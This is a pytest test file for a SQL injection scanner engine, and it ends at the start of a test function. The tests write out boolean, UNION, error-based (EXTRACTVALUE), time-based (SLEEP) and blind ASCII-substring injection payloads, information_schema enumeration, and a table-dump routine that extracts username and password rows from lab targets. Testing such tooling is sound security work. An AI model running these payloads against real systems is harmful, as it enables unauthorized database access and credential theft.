import hashlib
import pytest
from swarm.engines.scanner.engine import ScannerObservation
from swarm.engines.sql.engine import assess_get_parameter, classify_parameter_context


def response(url, body=b"baseline", duration=20, status=200):
    return ScannerObservation(url, status, duration, len(body), hashlib.sha256(body).hexdigest(),
                              "text/html", (), body)


@pytest.mark.parametrize(("value", "context"), [
    ("12", "numeric"), ("hello-world", "unquoted_token"),
    ('"hello"', "double_quoted_string"), ("'hello'", "single_quoted_string"),
    ("a b", "other"),
])
def test_parameter_contexts(value, context):
    assert classify_parameter_context("q", value).context == context


def test_boolean_metadata_profile_registry_is_extensible_and_only_enables_verified_dialects():
    from swarm.engines.sql.dbms import (
        BOOLEAN_METADATA_PROFILES, get_boolean_metadata_profiles,
        BOOLEAN_PREDICATE_PROFILES, get_boolean_predicate_profiles,
        get_extraction_capabilities,
    )

    profiles = get_boolean_metadata_profiles()
    assert tuple(profile.key for profile in profiles) == ("mysql", "postgresql")
    assert set(BOOLEAN_METADATA_PROFILES) == {"mysql", "postgresql"}
    assert BOOLEAN_METADATA_PROFILES["postgresql"].database_expression == "current_database()"
    assert all(1 <= profile.max_database_name_bytes <= 128 for profile in profiles)
    predicate_profiles = get_boolean_predicate_profiles()
    assert set(BOOLEAN_PREDICATE_PROFILES) == {
        "mysql", "postgresql", "microsoft_sql_server", "oracle", "sqlite", "ibm_db2"
    }
    assert all(profile.true_suffix.endswith("=1") and profile.false_suffix.endswith("=2")
               for profile in predicate_profiles)

    mysql = get_extraction_capabilities("mysql")
    postgresql = get_extraction_capabilities("postgresql")
    sql_server = get_extraction_capabilities("microsoft_sql_server")
    assert mysql.union_catalog and mysql.boolean_catalog and mysql.boolean_dump
    assert mysql.metadata_adapter == "mysql" and mysql.dump_adapter == "mysql"
    assert postgresql.boolean_current_database
    assert postgresql.boolean_catalog and postgresql.metadata_adapter == "postgresql"
    assert not postgresql.union_catalog and postgresql.boolean_dump
    assert postgresql.dump_adapter == "postgresql"
    assert not sql_server.boolean_current_database and not sql_server.union_catalog


def test_sensitive_parameters_rejected():
    with pytest.raises(ValueError):
        classify_parameter_context("session_token", "abc")


def test_get_assessment_does_not_assume_mysql_without_dbms_evidence():
    url = "https://example.test/item?id=7"
    seen = []
    def request(candidate):
        seen.append(candidate)
        return response(candidate)
    result = assess_get_parameter(url, "id", response(url), request, dbms=None)
    assert result.fingerprint == "Not identified"
    assert result.fingerprint_confidence == "unknown"
    assert not any("SLEEP" in item for item in seen)
    assert not any("SWARM_VERSION:" in item or "SWARM_DATABASE:" in item for item in seen)


def test_postgresql_quoted_numeric_parameter_boolean_differential_is_detected():
    from urllib.parse import parse_qs, unquote_plus, urlsplit

    url = "http://127.0.0.1:8080/?id=1"
    baseline_body = b"<article><h2>First article</h2><p>Known PostgreSQL fixture value</p></article>"

    def request(candidate):
        query = parse_qs(urlsplit(candidate).query, keep_blank_values=True)
        value = query["id"][0]
        decoded = unquote_plus(candidate)
        # The lab query is: WHERE id = '<id>'. The single-quoted predicate
        # pair is valid PostgreSQL syntax and produces a stable true/false
        # response differential without requiring an exposed DB error.
        if "' AND '1'='2" in value:
            return response(candidate, b"<p>No records found.</p>")
        if "' AND '1'='1" in value:
            return response(candidate, baseline_body)
        if decoded.endswith("%27"):
            return response(candidate, b"Database query failed", status=500)
        return response(candidate, baseline_body)

    result = assess_get_parameter(
        url, "id", response(url, baseline_body), request, dbms=None
    )
    assert any(
        '"detection":"active_boolean_differential"' in finding.evidence_json
        for finding in result.findings
    )


def test_get_assessment_reports_filter_interference_as_inconclusive():
    url = "https://example.test/item?id=7"
    def request(candidate):
        if candidate != url:
            return response(candidate, b"Not Acceptable", status=406)
        return response(candidate)
    result = assess_get_parameter(url, "id", response(url), request, dbms=None)
    assert "request_filter_interference" in result.techniques_run
    notice = next(item for item in result.payload_events if item["technique"] == "request_filter_interference")
    assert notice["statuses"] == [406]


def test_dbms_fingerprint_confidence_requires_distinct_signatures():
    url = "https://example.test/item?id=7"
    one_signal = response(url, b"You have an error in your SQL syntax")
    result = assess_get_parameter(url, "id", one_signal, lambda candidate: response(candidate), dbms=None)
    assert result.fingerprint == "mysql"
    assert result.fingerprint_confidence == "possible"
    two_signals = response(url, b"You have an error in your SQL syntax mysql_fetch()")
    stronger = assess_get_parameter(url, "id", two_signals, lambda candidate: response(candidate), dbms=None)
    assert stronger.fingerprint == "mysql"
    assert stronger.fingerprint_confidence == "probable"

def test_time_based_detection_requires_two_slow_repetitions():
    url = "https://example.test/item?id=7"
    seen = []
    def request(candidate):
        seen.append(candidate)
        return response(candidate, duration=2200 if "SLEEP" in candidate else 20)
    result = assess_get_parameter(url, "id", response(url), request, dbms="mysql")
    assert any('"detection":"active_time_delay"' in x.evidence_json for x in result.findings)
    assert sum("SLEEP" in x for x in seen) == 2


def test_time_based_detection_rejects_jitter_below_threshold():
    url = "https://example.test/item?id=7"
    def request(candidate):
        return response(candidate, duration=900 if "SLEEP" in candidate else 100)
    result = assess_get_parameter(url, "id", response(url, duration=100), request, dbms="mysql")
    assert not any('"detection":"active_time_delay"' in x.evidence_json for x in result.findings)


def test_union_result_marker_detected_without_row_extraction():
    url = "https://example.test/item?id=7"
    def request(candidate):
        return response(candidate, b"SWARM_UNION_7F3A91") if "SWARM_UNION_7F3A91" in candidate else response(candidate)
    result = assess_get_parameter(url, "id", response(url), request)
    assert any('"detection":"active_union_marker"' in x.evidence_json for x in result.findings)


def test_union_marker_in_reflected_submitted_payload_is_not_a_finding():
    url = "https://example.test/item?id=7"

    def request(candidate):
        return response(candidate, candidate.encode("utf-8"))

    result = assess_get_parameter(url, "id", response(url), request)
    assert not any(
        '"detection":"active_union_marker"' in item.evidence_json
        for item in result.findings
    )


def test_union_marker_survives_separate_payload_reflection_when_result_is_rendered():
    from urllib.parse import unquote_plus

    url = "https://example.test/item?id=7"

    def request(candidate):
        decoded = unquote_plus(candidate)
        if "UNION ALL SELECT" in decoded and "SWARM_UNION_7F3A91" in decoded:
            # The application echoes the request, but also renders the canary
            # separately as a database result.
            return response(candidate, (decoded + "<td>SWARM_UNION_7F3A91</td>").encode())
        return response(candidate)

    result = assess_get_parameter(url, "id", response(url), request)
    assert any(
        '"detection":"active_union_marker"' in item.evidence_json
        for item in result.findings
    )


def test_single_dbms_error_signature_selects_candidate_profile_without_overstating_confidence():
    from urllib.parse import unquote

    url = "https://example.test/item?id=7"
    seen = []
    baseline = response(url, b"You have an error in your SQL syntax")

    def request(candidate):
        seen.append(unquote(candidate))
        return response(candidate)

    result = assess_get_parameter(url, "id", baseline, request, dbms=None)
    assert result.fingerprint == "mysql"
    assert result.fingerprint_confidence == "possible"
    assert any("EXTRACTVALUE" in candidate for candidate in seen)
    assert any("SLEEP(2)" in candidate for candidate in seen)
    assert not any("SWARM_VERSION:" in candidate for candidate in seen)
    assert not any("SWARM_DATABASE_BEGIN:" in candidate for candidate in seen)
    assert any("SWARM_STACKED_" in candidate for candidate in seen)


def test_union_column_search_is_bounded():
    url = "https://example.test/item?id=7"
    seen = []
    result = assess_get_parameter(url, "id", response(url), lambda candidate: (seen.append(candidate) or response(candidate)))
    assert sum("UNION+ALL+SELECT" in x for x in seen) == 5
    assert "union" in result.techniques_run and "enumeration" in result.techniques_run


def test_version_enumeration_only_emits_dbms_banner():
    url = "https://example.test/item?id=7"
    def request(candidate):
        if "SWARM_VERSION" in candidate:
            return response(candidate, b"SWARM_VERSION:MySQL 8.4")
        if "SWARM_UNION_7F3A91" in candidate:
            return response(candidate, b"SWARM_UNION_7F3A91")
        return response(candidate)
    result = assess_get_parameter(url, "id", response(url), request, dbms="mysql")
    finding = next(x for x in result.findings if '"detection":"dbms_version_metadata"' in x.evidence_json)
    assert "MySQL 8.4" in finding.evidence_json


def test_database_metadata_rejects_reflected_sql_error_fragment():
    url = "https://example.test/item?id=7"

    def request(candidate):
        if "SWARM_DATABASE_BEGIN" in candidate:
            return response(candidate, b"near DATABASE() at line 1")
        if "SWARM_UNION_7F3A91" in candidate:
            return response(candidate, b"SWARM_UNION_7F3A91")
        return response(candidate)

    result = assess_get_parameter(url, "id", response(url), request, dbms="mysql")
    assert not any(
        '"detection":"dbms_database_metadata"' in item.evidence_json
        for item in result.findings
    )


def test_mysql_error_metadata_requires_repeatable_xpath_hex_value():
    from swarm.engines.sql.engine import _mysql_error_database_result_value

    submitted = (
        "7 AND EXTRACTVALUE(1,CONCAT(0x7e,'SWARM_ERR_BEGIN:',"
        "HEX(DATABASE()),':SWARM_ERR_END'))"
    )
    valid = response(
        "https://example.test/item?id=7",
        b"XPATH syntax error: '~SWARM_ERR_BEGIN:6d7574696c6c69646165:SWARM_ERR_END'",
    )
    reflected = response(
        "https://example.test/item?id=7",
        (
            "XPATH syntax error: '" + submitted + "'"
        ).encode(),
    )
    malformed = response(
        "https://example.test/item?id=7",
        b"XPATH syntax error: '~SWARM_ERR_BEGIN:6d75zz:SWARM_ERR_END'",
    )
    non_xpath = response(
        "https://example.test/item?id=7",
        b"SQL error: SWARM_ERR_BEGIN:6d7574696c6c69646165:SWARM_ERR_END",
    )
    assert _mysql_error_database_result_value(valid, submitted) == "mutillidae"
    assert _mysql_error_database_result_value(reflected, submitted) is None
    assert _mysql_error_database_result_value(malformed, submitted) is None
    assert _mysql_error_database_result_value(non_xpath, submitted) is None


def test_mysql_error_metadata_requires_two_matching_extractions():
    from swarm.engines.sql.engine import assess_get_parameter

    url = "https://example.test/item?id=7"
    calls = []
    database_values = iter(("mutillidae", "otherdb"))

    def request(candidate):
        calls.append(candidate)
        if "SWARM_ERR_7F3A91" in candidate:
            return response(
                candidate,
                b"XPATH syntax error: '~SWARM_ERR_7F3A91'",
            )
        if "SWARM_ERR_BEGIN" in candidate:
            value = next(database_values)
            return response(
                candidate,
                f"XPATH syntax error: '~SWARM_ERR_BEGIN:{value.encode().hex()}:SWARM_ERR_END'".encode(),
            )
        return response(candidate)

    result = assess_get_parameter(
        url, "id", response(url), request, dbms="mysql",
    )
    assert result.report["enumeration"]["confirmed"] is False
    assert result.report["enumeration"]["database_name"] is None
    assert result.report["techniques"]["enumeration"]["error_metadata_requests_used"] == 2
    assert not any(
        '"technique":"error_based_metadata"' in finding.evidence_json
        for finding in result.findings
    )


def test_mysql_error_metadata_accepts_repeatable_xpath_database_value():
    from swarm.engines.sql.engine import assess_get_parameter

    url = "https://example.test/item?id=7"
    seen = []

    def request(candidate):
        seen.append(candidate)
        if "SWARM_ERR_7F3A91" in candidate:
            return response(candidate, b"XPATH syntax error: '~SWARM_ERR_7F3A91'")
        if "SWARM_ERR_BEGIN" in candidate:
            return response(
                candidate,
                b"XPATH syntax error: '~SWARM_ERR_BEGIN:6d7574696c6c69646165:SWARM_ERR_END'",
            )
        return response(candidate)

    result = assess_get_parameter(
        url, "id", response(url), request, dbms="mysql",
    )
    assert result.report["enumeration"]["confirmed"] is True
    assert result.report["enumeration"]["database_name"] == "mutillidae"
    assert result.report["techniques"]["enumeration"]["error_metadata_requests_used"] == 2
    assert any(
        '"technique":"error_based_metadata"' in finding.evidence_json
        for finding in result.findings
    )
    assert sum("SWARM_ERR_BEGIN" in item for item in seen) == 2


def test_database_metadata_accepts_only_hex_delimited_result():
    from swarm.engines.sql.engine import _mysql_database_result_value

    submitted = "7' UNION ALL SELECT CONCAT('SWARM_DATABASE_BEGIN:',HEX(DATABASE()),':SWARM_DATABASE_END')-- "
    valid = response(
        "https://example.test/item?id=7",
        b"SWARM_DATABASE_BEGIN:6d7574696c6c69646165:SWARM_DATABASE_END",
    )
    reflected_error = response(
        "https://example.test/item?id=7",
        b"SWARM_DATABASE_BEGIN:HEX(DATABASE()),-- near DATABASE() at line 1",
    )
    assert _mysql_database_result_value(valid, submitted) == "mutillidae"
    assert _mysql_database_result_value(reflected_error, submitted) is None


def test_get_metadata_probes_are_skipped_without_confirmed_union_column_count():
    url = "https://example.test/item?id=7"
    seen = []

    def request(candidate):
        seen.append(candidate)
        return response(candidate)

    result = assess_get_parameter(url, "id", response(url), request, dbms="mysql")
    assert not any("SWARM_VERSION:" in item or "SWARM_DATABASE_BEGIN:" in item for item in seen)
    assert not any('"detection":"dbms_database_metadata"' in item.evidence_json for item in result.findings)


def test_unquoted_token_gets_quoted_string_variant():
    url = "https://example.test/item?q=alice"
    from swarm.engines.sql.engine import _boolean_pairs
    context = classify_parameter_context("q", "alice")
    assert any(name == "single_quoted_string_boolean_pair" for name, _, _ in _boolean_pairs(context, "mysql"))

def test_numeric_boolean_context_prefers_quoted_application_string_before_numeric():
    from swarm.engines.sql.engine import _boolean_pairs

    context = classify_parameter_context("id", "7")
    names = [name for name, _true, _false in _boolean_pairs(context, None)]
    assert names.index("single_quoted_string_boolean_pair") < names.index("numeric_and")


def test_current_database_metadata_is_limited_to_dbms_name():
    url = "https://example.test/item?id=7"
    def request(candidate):
        if "SWARM_DATABASE_BEGIN" in candidate:
            return response(candidate, b"SWARM_DATABASE_BEGIN:627567626f756e74795f6c6162:SWARM_DATABASE_END")
        if "SWARM_UNION" in candidate:
            return response(candidate, b"SWARM_UNION_7F3A91")
        return response(candidate)
    result = assess_get_parameter(url, "id", response(url), request, dbms="mysql")
    assert any('"detection":"dbms_database_metadata"' in x.evidence_json for x in result.findings)
    assert "bugbounty_lab" in next(x.evidence_json for x in result.findings if '"detection":"dbms_database_metadata"' in x.evidence_json)



@pytest.mark.parametrize(("dbms", "technique"), [
    ("mysql", "mysql_integer_predicate"),
    ("postgresql", "postgres_integer_predicate"),
    ("microsoft_sql_server", "mssql_integer_predicate"),
    ("oracle", "oracle_integer_predicate"),
    ("sqlite", "sqlite_integer_predicate"),
    ("ibm_db2", "db2_integer_predicate"),
])
def test_dbms_specific_boolean_predicate_variants(dbms, technique):
    from swarm.engines.sql.engine import _boolean_pairs
    context = classify_parameter_context("id", "7")
    pairs = _boolean_pairs(context, dbms)
    assert any(name == technique for name, _true, _false in pairs)
    selected = next(pair for pair in pairs if pair[0] == technique)
    assert selected[1] != selected[2]
    assert "1" in selected[1] and "2" in selected[2]



def test_mysql_get_runs_inline_and_read_only_stacked_checks():
    url = "https://example.test/item?id=7"
    seen = []

    def request(candidate):
        seen.append(candidate)
        return response(candidate)

    result = assess_get_parameter(url, "id", response(url), request, dbms="mysql")

    assert {"boolean", "error", "time", "union", "inline", "stacked", "enumeration"} <= set(result.techniques_run)
    assert any("SELECT+1" in candidate or "%28SELECT+1%29" in candidate for candidate in seen)
    assert any("SWARM_STACKED_7F3A91" in candidate for candidate in seen)
    assert not any("INSERT" in candidate or "UPDATE" in candidate or "DELETE" in candidate for candidate in seen)


def test_mysql_metadata_enumeration_supports_verified_boolean_oracle_without_union():
    import re
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import enumerate_mysql_metadata

    url = "https://example.test/book.php?bookisbn=978-1-44937-075-6"
    true_body = b"<html>book results</html>"
    false_body = b"<html>no matching book</html>"
    schema_value = (
        "SWARM_SCHEMAS:696e666f726d6174696f6e5f736368656d61,"
        "73746f7265"
    )
    calls = []

    def request(candidate):
        calls.append(candidate)
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["bookisbn"][0])
        if "UNION" in payload.upper():
            return response(candidate, b"SQL error: different number of columns")
        if "' AND '1'='2" in payload:
            return response(candidate, false_body)
        if "' AND '1'='1" in payload:
            return response(candidate, true_body)
        if "LENGTH(COALESCE((" in payload:
            threshold = int(re.search(r"\)\)>(\d+)", payload).group(1))
            return response(candidate, true_body if len(schema_value) > threshold else false_body)
        match = re.search(r"ASCII\(SUBSTRING\(.*?,(\d+),1\)\)+>(\d+)", payload)
        if match:
            position, threshold = map(int, match.groups())
            return response(candidate, true_body if ord(schema_value[position - 1]) > threshold else false_body)
        below = re.search(r"ASCII\(SUBSTRING\(.*?,(\d+),1\)\)+<32", payload)
        if below:
            position = int(below.group(1))
            return response(candidate, true_body if ord(schema_value[position - 1]) < 32 else false_body)
        above = re.search(r"ASCII\(SUBSTRING\(.*?,(\d+),1\)\)+>126", payload)
        if above:
            position = int(above.group(1))
            return response(candidate, true_body if ord(schema_value[position - 1]) > 126 else false_body)
        return response(candidate, true_body)

    result = enumerate_mysql_metadata(
        url, "bookisbn", request, include_tables=False,
        baseline=response(url, true_body),
        boolean_true_suffix="' AND '1'='1",
        boolean_false_suffix="' AND '1'='2",
    )

    assert result.extraction_mode == "boolean"
    assert result.schemas == ("information_schema", "store")
    assert result.tables == ()
    assert len(calls) <= 3600
    assert not any("UNION ALL SELECT" in unquote_plus(parse_qs(urlsplit(item).query)["bookisbn"][0]) for item in calls)


def test_mysql_metadata_enumeration_is_explicit_repeatable_and_metadata_only():
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import enumerate_mysql_metadata

    url = "https://example.test/item?id=7"
    calls = []

    def request(candidate):
        calls.append(candidate)
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        if "SWARM_UNION_7F3A91" in payload:
            return response(candidate, b"SWARM_UNION_7F3A91")
        if "SWARM_SCHEMAS:" in payload:
            body = b"SWARM_SCHEMAS:696e666f726d6174696f6e5f736368656d61,6d7574696c6c69646165"
        elif "SWARM_TABLES:" in payload:
            body = b"SWARM_TABLES:6163636f756e7473,626f6f6b73,7573657273"
        elif "SWARM_COLUMNS:" in payload:
            body = b"SWARM_COLUMNS:69643a696e74,757365726e616d653a7661726368617228363429,637265617465645f61743a6461746574696d65"
        else:
            body = b""
        return response(candidate, body)

    result = enumerate_mysql_metadata(
        url, "id", request, union_columns=3,
        database_name="mutillidae", table_name="users",
    )

    assert result.schemas == ("information_schema", "mutillidae")
    assert result.tables == ("accounts", "books", "users")
    assert result.columns == (
        ("id", "int"), ("username", "varchar(64)"), ("created_at", "datetime"),
    )
    assert len(calls) == 8
    decoded = [unquote_plus(parse_qs(urlsplit(item).query)["id"][0]) for item in calls]
    metadata_queries = [item for item in decoded if "information_schema." in item]
    assert metadata_queries
    assert all("information_schema." in item for item in metadata_queries)
    assert any("table_schema=0x6d7574696c6c69646165" in item for item in decoded)
    assert any("table_name=0x7573657273" in item for item in decoded)
    assert not any("SELECT *" in item or "FROM users" in item for item in decoded)
    assert all("LIMIT 50" in item or "LIMIT 100" in item for item in metadata_queries)


def test_mysql_metadata_enumeration_finds_seven_quoted_columns_and_later_visible_column():
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import enumerate_mysql_metadata

    url = "http://192.168.107.111/store/book.php?bookisbn=978-1-44937-075-6"
    seen = []

    def request(candidate):
        seen.append(candidate)
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["bookisbn"][0])
        markers = ["SWARM_UNION_7F3A91", *(f"SWARM_UCOL_{index:02d}_7F3A91" for index in range(2, 8))]
        if (
            "' AND 1=2 UNION ALL SELECT " in payload
            and all(marker in payload for marker in markers)
        ):
            return response(candidate, markers[2].encode())
        if "SWARM_SCHEMAS:" in payload:
            return response(
                candidate,
                b"SWARM_SCHEMAS:696e666f726d6174696f6e5f736368656d61,73746f7265",
            )
        return response(candidate)

    result = enumerate_mysql_metadata(
        url, "bookisbn", request, include_tables=False,
    )

    assert result.schemas == ("information_schema", "store")
    assert result.database_name == ""
    assert any("SWARM_UCOL_07_7F3A91" in unquote_plus(parse_qs(urlsplit(item).query)["bookisbn"][0])
               for item in seen)
    assert all("COLLATE utf8mb4_bin" not in unquote_plus(item) for item in seen)
    metadata_payloads = [
        payload for item in seen
        if "SWARM_SCHEMAS:" in (payload := unquote_plus(parse_qs(urlsplit(item).query)["bookisbn"][0]))
    ]
    assert len(metadata_payloads) == 2
    assert all("' AND 1=2 UNION ALL SELECT " in item for item in metadata_payloads)
    assert all(item.count("NULL") == 6 for item in metadata_payloads)


def test_mysql_metadata_enumeration_automatically_finds_union_shape_and_database():
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import enumerate_mysql_metadata

    url = "https://example.test/item?id=7"
    calls = []

    def request(candidate):
        calls.append(candidate)
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        if "SWARM_UNION_7F3A91" in payload:
            body = b"SWARM_UNION_7F3A91"
        elif "SWARM_DATABASE_BEGIN" in payload:
            body = b"SWARM_DATABASE_BEGIN:6d7574696c6c69646165:SWARM_DATABASE_END"
        elif "SWARM_SCHEMAS:" in payload:
            body = b"SWARM_SCHEMAS:696e666f726d6174696f6e5f736368656d61,6d7574696c6c69646165"
        else:
            body = b""
        return response(candidate, body)

    result = enumerate_mysql_metadata(url, "id", request, include_tables=False)
    assert result.database_name == ""
    assert result.schemas == ("information_schema", "mutillidae")
    assert len(calls) == 6


def test_mysql_dump_is_explicit_bounded_and_repeatable():
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import dump_mysql_table_data

    url = "https://example.test/item?id=7"
    seen = []
    encoded = (b"1\x1fadmin").hex()

    def request(candidate):
        seen.append(candidate)
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        if "SWARM_UNION_7F3A91" in payload:
            return response(candidate, b"SWARM_UNION_7F3A91")
        if "SWARM_DUMP_BEGIN" in payload:
            return response(candidate, f"SWARM_DUMP_BEGIN:{encoded}:SWARM_DUMP_END".encode())
        return response(candidate)

    rows = dump_mysql_table_data(
        url, "id", request, database_name="mutillidae", table_name="users",
        columns=("id", "username"), union_columns=2, max_rows=1,
    )
    assert rows == (("1", "admin"),)
    payload = unquote_plus(parse_qs(urlsplit(seen[-1]).query)["id"][0])
    assert "LIMIT 0,1" in payload
    assert "SELECT *" not in payload


def test_mysql_dump_uses_the_verified_visible_union_result_column():
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import dump_mysql_table_data

    url = "https://example.test/item?id=7"
    dump_payloads = []
    encoded = (b"alice\x1fsecret").hex()

    def request(candidate):
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        if "SWARM_UCOL_02_7F3A91" in payload:
            return response(candidate, b"SWARM_UCOL_02_7F3A91")
        if "SWARM_DUMP_BEGIN" in payload:
            dump_payloads.append(payload)
            return response(candidate, f"SWARM_DUMP_BEGIN:{encoded}:SWARM_DUMP_END".encode())
        return response(candidate)

    rows = dump_mysql_table_data(
        url, "id", request, database_name="mutillidae", table_name="accounts",
        columns=("username", "password"), union_columns=2, max_rows=1,
    )

    assert rows == (("alice", "secret"),)
    assert len(dump_payloads) == 2
    assert all("UNION ALL SELECT NULL,CONCAT(" in payload for payload in dump_payloads)


def test_mysql_metadata_enumeration_rejects_reflected_query_without_result_marker():
    from swarm.engines.sql.engine import enumerate_mysql_metadata

    url = "https://example.test/item?id=7"

    def request(candidate):
        return response(candidate, candidate.encode("utf-8"))

    with pytest.raises(ValueError, match="worker-side verification"):
        enumerate_mysql_metadata(
            url, "id", request, union_columns=2, database_name="mutillidae",
        )


def test_mysql_metadata_enumeration_validates_union_column_bound():
    from swarm.engines.sql.engine import enumerate_mysql_metadata

    with pytest.raises(ValueError, match="column count"):
        enumerate_mysql_metadata(
            "https://example.test/item?id=7", "id", lambda candidate: response(candidate),
            union_columns=21, database_name="mutillidae",
        )


def test_mysql_post_runs_boolean_error_time_union_inline_and_stacked_read_only_checks():
    import json
    from urllib.parse import parse_qs
    from swarm.engines.sql.engine import assess_post_parameter

    url = "https://example.test/search"
    calls = []

    def request(body):
        calls.append(body)
        value = parse_qs(body).get("username", [""])[0]
        if "SWARM_VERSION" in value:
            return response(url, b"SWARM_VERSION:MySQL 8.4")
        if "SWARM_DATABASE_BEGIN" in value:
            return response(url, b"SWARM_DATABASE_BEGIN:6d7574696c6c69646165:SWARM_DATABASE_END")
        if "SWARM_UNION_7F3A91" in value:
            return response(url, b"SWARM_UNION_7F3A91")
        if "SWARM_STACKED_7F3A91" in value:
            return response(url, b"SWARM_STACKED_7F3A91")
        if "EXTRACTVALUE" in value:
            return response(url, b"XPATH syntax error: SWARM_ERR_7F3A91")
        if "SLEEP(2)" in value:
            return response(url, duration=2200)
        if "OR '1'='1" in value:
            return response(url, b"<html>matching user</html>")
        if "OR '1'='2" in value:
            return response(url, b"<html>no matching user</html>")
        return response(url, b"<html>matching user</html>")

    result = assess_post_parameter(
        url, "username", (("username", "swarmprobe"), ("submit", "Search")),
        "swarmprobe", request, dbms="mysql",
        form_page_url="https://example.test/search-form",
    )

    assert {"boolean", "error", "time", "union", "inline", "stacked", "enumeration"} <= set(result.techniques_run)
    detections = {json.loads(item.evidence_json)["detection"] for item in result.findings}
    assert "active_boolean_differential" in detections
    assert "active_time_delay" in detections
    assert "active_union_marker" in detections
    assert "mysql_stacked_constant_marker" in detections
    assert "dbms_version_metadata" in detections
    assert "dbms_database_metadata" in detections
    assert all("submit=Search" in body for body in calls)
    assert not any("FROM+users" in body or "INTO+OUTFILE" in body for body in calls)


def test_mysql_post_login_context_includes_comment_terminated_boolean_pair():
    from urllib.parse import parse_qs
    from swarm.engines.sql.engine import assess_post_parameter

    url = "https://example.test/mutillidae/index.php"
    sent = []

    def request(body):
        value = parse_qs(body).get("username", [""])[0]
        sent.append(value)
        if "' OR '1'='1'-- " in value:
            return response(url, b"<html>Welcome</html>")
        return response(url, b"<html>Login failed</html>")

    result = assess_post_parameter(
        url, "username",
        (("username", "swarmprobe"), ("password", ""), ("login-php-submit-button", "Login")),
        "swarmprobe", request, dbms="mysql",
        form_page_url="https://example.test/mutillidae/index.php",
    )

    assert any("' OR '1'='1'-- " in value for value in sent)
    assert any("' OR '1'='2'-- " in value for value in sent)
    assert any("Boolean" in item.title for item in result.findings)


def test_mysql_post_keeps_only_selected_parameter_mutable():
    from urllib.parse import parse_qs
    from swarm.engines.sql.engine import assess_post_parameter

    url = "https://example.test/search"
    observed = []

    def request(body):
        fields = parse_qs(body)
        observed.append(fields)
        return response(url)

    assess_post_parameter(
        url, "username",
        (("username", "swarmprobe"), ("page", "lookup.php"), ("csrf_token", "ephemeral")),
        "swarmprobe", request, dbms="mysql",
    )
    assert observed
    assert all(fields["page"] == ["lookup.php"] for fields in observed)
    assert all(fields["csrf_token"] == ["ephemeral"] for fields in observed)
    assert all(len(fields["username"]) == 1 for fields in observed)



def test_mysql_get_detects_only_read_only_stacked_constant_marker():
    url = "https://example.test/item?id=7"

    def request(candidate):
        if "SWARM_STACKED_7F3A91" in candidate:
            return response(candidate, b"SWARM_STACKED_7F3A91")
        return response(candidate)

    result = assess_get_parameter(url, "id", response(url), request, dbms="mysql")
    finding = next(
        item for item in result.findings
        if '"detection":"mysql_stacked_constant_marker"' in item.evidence_json
    )
    assert '"read_only":true' in finding.evidence_json
    assert "FROM" not in finding.evidence_json


def test_first_row_only_page_unions_require_false_predicate_suppression():
    from urllib.parse import parse_qs, unquote_plus, urlsplit

    url = "https://example.test/item?id=7"
    baseline_body = b"<html><td>original database row</td></html>"
    seen = []

    def request(candidate):
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        seen.append(payload)
        # Simulates an application that renders only the first result row:
        # the UNION canary is visible only when the original row is suppressed.
        if "' AND 1=2 UNION ALL SELECT " in payload and "SWARM_UNION_7F3A91" in payload:
            return response(candidate, b"<html><td>SWARM_UNION_7F3A91</td></html>")
        return response(candidate, baseline_body)

    result = assess_get_parameter(
        url, "id", response(url, baseline_body), request, dbms="mysql"
    )
    union_findings = [
        item for item in result.findings
        if '"detection":"active_union_marker"' in item.evidence_json
    ]
    assert union_findings
    assert result.report["union"]["column_count"] == 1
    assert result.report["union"]["visible_columns"] == [1]
    assert any("AND 1=2 UNION ALL SELECT" in item for item in seen)
    assert not any(
        "UNION ALL SELECT" in item and "AND 1=2" not in item
        for item in seen
    )


def test_union_marker_only_inside_sql_error_text_is_rejected():
    url = "https://example.test/item?id=7"

    def request(candidate):
        if "SWARM_UNION_7F3A91" in candidate:
            return response(
                candidate,
                b"Can't retrieve data You have an error in your SQL syntax near "
                b"'SWARM_UNION_7F3A91' at line 1",
            )
        return response(candidate)

    result = assess_get_parameter(url, "id", response(url), request, dbms="mysql")
    assert not any(
        '"detection":"active_union_marker"' in item.evidence_json
        for item in result.findings
    )
    assert result.report["union"] is None
    assert result.report["techniques"]["union"]["status"] == "negative"


def test_version_metadata_rejects_marker_inside_sql_error_fragment():
    url = "https://example.test/item?id=7"

    def request(candidate):
        if "SWARM_VERSION:" in candidate:
            return response(
                candidate,
                b"Can't retrieve data You have an error in your SQL syntax near "
                b"'SWARM_VERSION:',VERSION())-- '' at line 1",
            )
        if "SWARM_UNION_7F3A91" in candidate:
            return response(candidate, b"SWARM_UNION_7F3A91")
        return response(candidate)

    result = assess_get_parameter(url, "id", response(url), request, dbms="mysql")
    assert not any(
        '"detection":"dbms_version_metadata"' in item.evidence_json
        for item in result.findings
    )
    assert result.report["enumeration"]["attempted"] is True
    assert result.report["enumeration"]["confirmed"] is False


def test_metadata_requires_two_matching_responses():
    from urllib.parse import parse_qs, unquote_plus, urlsplit
    from swarm.engines.sql.engine import enumerate_mysql_metadata

    url = "https://example.test/item?id=7"
    schema_values = [
        b"SWARM_SCHEMAS:696e666f726d6174696f6e5f736368656d61",
        b"SWARM_SCHEMAS:6d7574696c6c69646165",
    ]
    calls = 0

    def request(candidate):
        nonlocal calls
        payload = unquote_plus(parse_qs(urlsplit(candidate).query)["id"][0])
        if "SWARM_UNION_7F3A91" in payload:
            return response(candidate, b"SWARM_UNION_7F3A91")
        if "SWARM_SCHEMAS:" in payload:
            calls += 1
            return response(candidate, schema_values[(calls - 1) % 2])
        return response(candidate)

    with pytest.raises(ValueError, match="not repeatable"):
        enumerate_mysql_metadata(
            url, "id", request, union_columns=1, database_name="mutillidae",
            include_tables=False,
        )


def test_dual_query_endpoint_uses_repeatable_boolean_metadata_fallback():
    import re
